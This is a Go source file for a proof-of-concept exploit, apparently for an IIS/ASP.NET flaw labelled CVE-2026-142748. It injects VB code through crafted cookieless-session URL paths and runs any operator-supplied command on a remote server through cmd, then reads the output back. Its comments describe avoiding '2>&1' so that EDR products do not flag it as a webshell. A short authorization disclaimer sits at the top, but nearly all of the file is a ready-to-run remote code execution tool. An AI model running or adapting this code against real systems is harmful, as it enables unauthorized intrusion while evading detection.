// Package poc runs a command on a target that the fingerprint already
// identified as Microsoft IIS with ASP.NET Framework, using the
// CVE-2026-142748 request chain.
//
// Two modes share the same chain:
//   - verification: the fixed command "whoami" proves code execution without
//     changing anything on the target.
//   - execution: an operator-supplied command runs on the target and its
//     stdout and stderr are read back.
//
// The landing page is a DCS-compressed ASP.NET page inside WinSxS. The exact
// directory name depends on the .NET Framework build, so the candidate list is
// enumerated from an embedded list and can be extended at run time.
//
// Only use it on systems you own or are written-authorized to test. The
// request chain abuses the vulnerability, so an unprepared target may log
// errors or restart its application pool.
package poc

import (
	"bytes"
	"context"
	"crypto/rand"
	"crypto/tls"
	_ "embed"
	"encoding/hex"
	"fmt"
	"io"
	"net"
	"regexp"
	"strconv"
	"strings"
	"time"
	"unicode/utf8"
)

// VerifyCommand is the fixed read-only command used by --poc enable without
// --cmd. A whoami result proves execution and changes nothing.
const VerifyCommand = "whoami"

// EndMarker is appended to the redirected stdout so a complete read-back can be
// told apart from a partially written temp file.
const EndMarker = "NEMESIIS-END"

const (
	outFile = "o"
	errFile = "e"
	// cmdHeader carries the command line for the spawn payload.
	cmdHeader = "X-C"

	// maxSegmentDefault is the default http.sys UrlSegmentMaxLength. The
	// injected fragment is one URL path segment; a longer one is rejected
	// with 400 before IIS sees it.
	maxSegmentDefault = 260
	dotsDefault       = 8
	pathInfoPad       = "ssssssssssssssssssssssssssssssssssssssssss"
	pathInfoQuery     = "?x"

	// lineSeparator is a VB line separator and a legal filename character.
	lineSeparator = "\u2028"
	// openQuote and closeQuote are VB string delimiters and legal filename
	// characters. The ASCII double quote is not usable in a filename.
	openQuote  = "\u201c"
	closeQuote = "\u201d"

	defaultReadRetries = 3
	defaultReadDelay   = 500 * time.Millisecond
	defaultTimeout     = 5 * time.Second
)

// winsxsText is the embedded landing-page list. It covers .NET Framework 2.0
// through 4.8.1 on Windows 7 through Windows 11, including ARM64.
//
//go:embed winsxs.txt
var winsxsText string

// Site is one HTTP endpoint to attack, with the scheme the fingerprint used.
// Name is the hostname to send in the Host header and TLS SNI when the target
// was given as a hostname or URL; empty means Host is the dialed IP.
type Site struct {
	Scheme string
	Host   string
	Port   int
	Name   string
}

// Config is the target-specific part of a run. Zero values fall back to the
// defaults that fit an unmodified IIS.
type Config struct {
	// BasePath is the application virtual directory. Empty means "/".
	BasePath string
	// Dots is the number of "..." segments walked back to the drive root.
	// A webroot nested deeper than the default needs a larger value.
	Dots int
	// MaxSegment is the http.sys UrlSegmentMaxLength. Raise it only when the
	// target changed that registry value.
	MaxSegment int
	// Candidates is the WinSxS landing list. Empty uses the embedded list.
	Candidates []string
	// ReadRetries and ReadDelay control the read-back retry.
	ReadRetries int
	ReadDelay   time.Duration
}

func (c Config) withDefaults() Config {
	if c.BasePath == "" {
		c.BasePath = "/"
	}
	if c.Dots <= 0 {
		c.Dots = dotsDefault
	}
	if c.MaxSegment <= 0 {
		c.MaxSegment = maxSegmentDefault
	}
	if c.ReadRetries <= 0 {
		c.ReadRetries = defaultReadRetries
	}
	if c.ReadDelay <= 0 {
		c.ReadDelay = defaultReadDelay
	}
	if len(c.Candidates) == 0 {
		c.Candidates = ParseCandidates(winsxsText)
	}
	return c
}

// ParseCandidates reads a candidate list: one directory name per line, text
// after '#' ignored, duplicates removed while keeping the order. A line that
// already contains a path keeps it; a bare directory name is placed under
// Windows/WinSxS and pointed at default.aspx.
func ParseCandidates(text string) []string {
	out := make([]string, 0)
	seen := make(map[string]bool)
	for _, raw := range strings.Split(text, "\n") {
		name := raw
		if idx := strings.Index(name, "#"); idx >= 0 {
			name = name[:idx]
		}
		name = strings.TrimSpace(name)
		if name == "" || seen[name] {
			continue
		}
		seen[name] = true
		out = append(out, name)
	}
	return out
}

// landingPaths turns candidate directory names into page paths relative to the
// drive root.
func landingPaths(candidates []string) []string {
	out := make([]string, 0, len(candidates))
	for _, entry := range candidates {
		entry = strings.ReplaceAll(entry, "\\", "/")
		if strings.HasPrefix(entry, "Windows/") || strings.Contains(entry, "/") {
			out = append(out, strings.TrimPrefix(entry, "/"))
			continue
		}
		out = append(out, "Windows/WinSxS/"+entry+"/default.aspx")
	}
	return out
}

// Result is the outcome of one run against one endpoint.
type Result struct {
	// Attempted is true once a request was sent.
	Attempted bool
	// Executed is true when the command ran and a complete read-back arrived.
	Executed bool
	// Verified is true when the run was a verification and the read-back was a
	// complete account name. Execution with an operator command sets Executed
	// instead.
	Verified bool
	Command  string
	Stdout   string
	Stderr   string
	// Landing is the page path that answered, for reporting only.
	Landing     string
	Tried       int
	SpawnStatus int
	ReadStatus  int
	Reason      string
}

type payloadKind int

const (
	kindSpawn payloadKind = iota
	kindRead
)

// payloadLines returns the VB injected through the file name. The trailing
// sentinel comment makes the compiler swallow the rest of the generated line.
func payloadLines(kind payloadKind) []string {
	head := ":" + closeQuote + ",1)"
	var body []string
	switch kind {
	case kindSpawn:
		// CreateProcess only: ShellExecute needs PATH, which hardened worker
		// accounts may not have. The output is read by the separate read
		// request because this segment cannot also fit the write.
		body = []string{
			"Diagnostics.Process.Start(New Diagnostics.ProcessStartInfo(" +
				openQuote + "cmd" + closeQuote + "," +
				"HttpContext.Current.Request.Headers(" + openQuote + cmdHeader + closeQuote + "))" +
				"With{.UseShellExecute=False}).WaitForExit()",
		}
	case kindRead:
		body = []string{
			"Dim r=HttpContext.Current.Response",
			"Dim t=System.IO.Path.GetTempPath",
			"r.WriteFile(t & " + openQuote + outFile + closeQuote + ")",
			"r.WriteFile(t & " + openQuote + errFile + closeQuote + ")",
			"r.End",
		}
	default:
		panic("unknown payload kind")
	}
	lines := []string{head, "#If P=0", "End Sub", "Shared Sub New"}
	lines = append(lines, body...)
	lines = append(lines, "End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf")
	return lines
}

func payloadText(kind payloadKind) string {
	return strings.Join(payloadLines(kind), lineSeparator)
}

// commandLine wraps the command and splits stdout and stderr into two temp
// files. "2>&1" is deliberately avoided: several EDR products treat it as a
// webshell signature and block the process.
func commandLine(command string) string {
	return "/c (" + command + ") > %TEMP%\\" + outFile +
		" 2> %TEMP%\\" + errFile +
		" & echo " + EndMarker + ">>%TEMP%\\" + outFile
}

// safeURLChars are sent verbatim; everything else is percent-encoded as UTF-8.
const safeURLChars = "abcdefghijklmnopqrstuvwxyz" +
	"ABCDEFGHIJKLMNOPQRSTUVWXYZ" +
	"0123456789" +
	"-._~!$'()*+,;=:@&"

func pct(text string) string {
	var b strings.Builder
	for _, r := range text {
		if r < 0x80 && strings.ContainsRune(safeURLChars, r) {
			b.WriteRune(r)
			continue
		}
		for _, by := range []byte(string(r)) {
			fmt.Fprintf(&b, "%%%02X", by)
		}
	}
	return b.String()
}

func checkSegment(segment string) error {
	for _, bad := range []string{"/", "?", "\\", "\r", "\n", "\x00", "\""} {
		if strings.Contains(segment, bad) {
			return fmt.Errorf("payload contains forbidden character %q", bad)
		}
	}
	return nil
}

func newNonce() string {
	var raw [4]byte
	if _, err := rand.Read(raw[:]); err != nil {
		// A nonce collision only repeats a virtual path, so a time-based value
		// is an acceptable fallback.
		return fmt.Sprintf("%08x", time.Now().UnixNano()&0xffffffff)
	}
	return hex.EncodeToString(raw[:])
}

// cookielessPath wraps the injection segment in a cookieless session and adds a
// PathInfo tail that reduces Request.Path to "/".
func cookielessPath(basePath, segment, suffix string, pathInfoDepth int) string {
	return strings.TrimSuffix(basePath, "/") +
		"/(X(A))/" + pct(segment) +
		suffix +
		"/" + pathInfoPad +
		"/..?" + strings.Repeat("\\..", pathInfoDepth) +
		pathInfoQuery
}

// buildPathUniversal walks back to the drive root with "..." segments, which
// legacy .NET Framework treats as "..", and lands on the WinSxS page.
func buildPathUniversal(targetRel, basePath, body, nonce string, dots, maxSegment int) (string, error) {
	if maxSegment <= 0 {
		maxSegment = maxSegmentDefault
	}
	if dots <= 0 {
		dots = dotsDefault
	}
	segment := body + lineSeparator + "'" + nonce
	if err := checkSegment(segment); err != nil {
		return "", err
	}
	// http.sys counts characters, and the payload carries multi-byte ones.
	if n := utf8.RuneCountInString(segment); n > maxSegment {
		return "", fmt.Errorf("injection segment is %d chars, limit is %d", n, maxSegment)
	}
	components := strings.Split(targetRel, "/")
	// The "\\.." count must match the segment count before normalization so
	// Request.Path becomes "/" while PathInfo still throws after compile.
	depth := 1 + dots + len(components) + 1
	suffix := strings.Repeat("/...", dots) + "/" + targetRel
	return cookielessPath(basePath, segment, suffix, depth), nil
}

// request sends one raw request. The path must reach the wire byte for byte,
// so this does not use net/http.
func request(ctx context.Context, site Site, path string, headers [][2]string, timeout time.Duration) (int, []byte, error) {
	if timeout <= 0 {
		timeout = defaultTimeout
	}
	addr := net.JoinHostPort(site.Host, strconv.Itoa(site.Port))
	dialer := net.Dialer{Timeout: timeout}
	conn, err := dialer.DialContext(ctx, "tcp", addr)
	if err != nil {
		return 0, nil, err
	}
	defer conn.Close()

	if err := conn.SetDeadline(time.Now().Add(timeout)); err != nil {
		return 0, nil, err
	}
	tlsName := site.Host
	if site.Name != "" {
		tlsName = site.Name
	}
	if site.Scheme == "https" {
		tlsConn := tls.Client(conn, &tls.Config{
			ServerName: tlsName,
			// The fingerprint already accepted this certificate; targets are
			// raw IP addresses, so there is no matching name to check.
			InsecureSkipVerify: true, //nolint:gosec // IP target, fingerprint only
			MinVersion:         tls.VersionTLS10,
		})
		if err := tlsConn.HandshakeContext(ctx); err != nil {
			return 0, nil, err
		}
		conn = tlsConn
	}

	hostHeader := addr
	if site.Name != "" {
		if site.Scheme == "http" && site.Port == 80 || site.Scheme == "https" && site.Port == 443 {
			hostHeader = site.Name
		} else {
			hostHeader = net.JoinHostPort(site.Name, strconv.Itoa(site.Port))
		}
	}
	var req strings.Builder
	req.WriteString("GET " + path + " HTTP/1.1\r\n")
	req.WriteString("Host: " + hostHeader + "\r\n")
	req.WriteString("User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\n")
	req.WriteString("Accept: */*\r\n")
	req.WriteString("Accept-Encoding: identity\r\n")
	req.WriteString("Connection: close\r\n")
	for _, h := range headers {
		req.WriteString(h[0] + ": " + h[1] + "\r\n")
	}
	req.WriteString("\r\n")
	if _, err := io.WriteString(conn, req.String()); err != nil {
		return 0, nil, err
	}

	var raw bytes.Buffer
	buf := make([]byte, 32<<10)
	for {
		n, err := conn.Read(buf)
		if n > 0 {
			raw.Write(buf[:n])
		}
		if err != nil {
			break
		}
	}
	status, body := splitResponse(raw.Bytes())
	return status, body, nil
}

func splitResponse(raw []byte) (int, []byte) {
	head, body, found := bytes.Cut(raw, []byte("\r\n\r\n"))
	if !found {
		return 0, raw
	}
	if bytes.Contains(bytes.ToLower(head), []byte("transfer-encoding: chunked")) {
		body = dechunk(body)
	}
	status := 0
	if line, _, ok := bytes.Cut(head, []byte("\r\n")); ok || len(head) > 0 {
		fields := strings.Fields(string(line))
		if len(fields) >= 2 {
			status, _ = strconv.Atoi(fields[1])
		}
	}
	return status, body
}

func dechunk(body []byte) []byte {
	var out bytes.Buffer
	rest := body
	for len(rest) > 0 {
		line, after, ok := bytes.Cut(rest, []byte("\r\n"))
		if !ok {
			return body
		}
		sizeText, _, _ := bytes.Cut(line, []byte(";"))
		size, err := strconv.ParseInt(strings.TrimSpace(string(sizeText)), 16, 64)
		if err != nil || size < 0 {
			return body
		}
		if size == 0 {
			return out.Bytes()
		}
		if int64(len(after)) < size+2 {
			return body
		}
		out.Write(after[:size])
		rest = after[size+2:]
	}
	return out.Bytes()
}

// latin1 maps bytes to runes one to one. The read-back contains raw file bytes,
// so UTF-8 decoding would mangle a non-ASCII account name or command output.
func latin1(raw []byte) string {
	runes := make([]rune, len(raw))
	for i, b := range raw {
		runes[i] = rune(b)
	}
	return string(runes)
}

// whoamiPattern matches a Windows account name as whoami prints it, for example
// "nt authority\system", "iis apppool\defaultapppool", or "corp\jdoe".
var whoamiPattern = regexp.MustCompile(`^[\p{L}\p{N} ._$-]+\\[\p{L}\p{N} ._$-]+$`)

// validWhoami accepts only a plausible single account line. Anything else, such
// as an error page, a path, or a partial temp file, is rejected so a
// verification cannot be filled by a response that merely reflected input.
func validWhoami(out string) bool {
	if out == "" || len(out) > 128 || strings.ContainsAny(out, "\r\n") {
		return false
	}
	if strings.Count(out, "\\") != 1 {
		return false
	}
	if !whoamiPattern.MatchString(out) {
		return false
	}
	lower := strings.ToLower(out)
	for _, bad := range []string{"error", "not recognized", "denied", "http/1.", "<", ">"} {
		if strings.Contains(lower, bad) {
			return false
		}
	}
	return true
}

func header(name, value string) [][2]string {
	return [][2]string{{name, value}}
}

// Run executes command on one endpoint. It returns Executed only when the
// read-back ended with EndMarker, which means the command ran to completion.
// For a verification call, run Verify instead.
func Run(ctx context.Context, site Site, cfg Config, command string, timeout time.Duration) Result {
	cfg = cfg.withDefaults()
	res := Result{Attempted: true, Command: command}
	if strings.TrimSpace(command) == "" {
		res.Reason = "empty command"
		return res
	}
	spawn := payloadText(kindSpawn)
	read := payloadText(kindRead)
	cmd := commandLine(command)

	networkFailures := 0
	for _, rel := range landingPaths(cfg.Candidates) {
		if err := ctx.Err(); err != nil {
			res.Reason = "stopped: " + err.Error()
			return res
		}
		res.Tried++
		spawnPath, err := buildPathUniversal(rel, cfg.BasePath, spawn, newNonce(), cfg.Dots, cfg.MaxSegment)
		if err != nil {
			// The payload does not fit this configuration at all; trying other
			// landing pages cannot help.
			res.Reason = err.Error()
			return res
		}
		status, _, err := request(ctx, site, spawnPath, header(cmdHeader, cmd), timeout)
		if err != nil {
			networkFailures++
			res.Reason = "spawn request failed: " + err.Error()
			if networkFailures >= 3 {
				return res
			}
			continue
		}
		networkFailures = 0
		res.SpawnStatus = status
		// 200 and 500 both mean the page compiled: 500 is the "leading .."
		// exception thrown after the shared constructor already ran.
		if status != 200 && status != 500 {
			continue
		}
		for attempt := 0; attempt < cfg.ReadRetries; attempt++ {
			if err := ctx.Err(); err != nil {
				res.Reason = "stopped: " + err.Error()
				return res
			}
			readPath, err := buildPathUniversal(rel, cfg.BasePath, read, newNonce(), cfg.Dots, cfg.MaxSegment)
			if err != nil {
				res.Reason = err.Error()
				return res
			}
			readStatus, body, err := request(ctx, site, readPath, nil, timeout)
			if err != nil {
				res.Reason = "read-back request failed: " + err.Error()
				break
			}
			res.ReadStatus = readStatus
			text := latin1(body)
			if idx := strings.Index(text, EndMarker); idx >= 0 {
				res.Executed = true
				res.Landing = rel
				res.Stdout = strings.Trim(text[:idx], " \t\r\n")
				res.Stderr = strings.Trim(text[idx+len(EndMarker):], " \t\r\n")
				res.Reason = ""
				return res
			}
			if readStatus != 200 {
				res.Reason = fmt.Sprintf("read-back returned HTTP %d", readStatus)
				break
			}
			select {
			case <-ctx.Done():
				res.Reason = "stopped: " + ctx.Err().Error()
				return res
			case <-time.After(cfg.ReadDelay):
			}
		}
	}
	if res.Reason == "" {
		res.Reason = "the target did not run the payload on any landing page"
	}
	return res
}

// Verify runs the fixed whoami check. Verified is true only when a complete
// account name came back, so the affected list cannot be filled by a response
// that merely reflected input.
func Verify(ctx context.Context, site Site, cfg Config, timeout time.Duration) Result {
	res := Run(ctx, site, cfg, VerifyCommand, timeout)
	if !res.Executed {
		return res
	}
	if !validWhoami(res.Stdout) {
		res.Reason = "read-back completed but the whoami output did not look like an account name"
		res.Executed = false
		return res
	}
	res.Verified = true
	return res
}
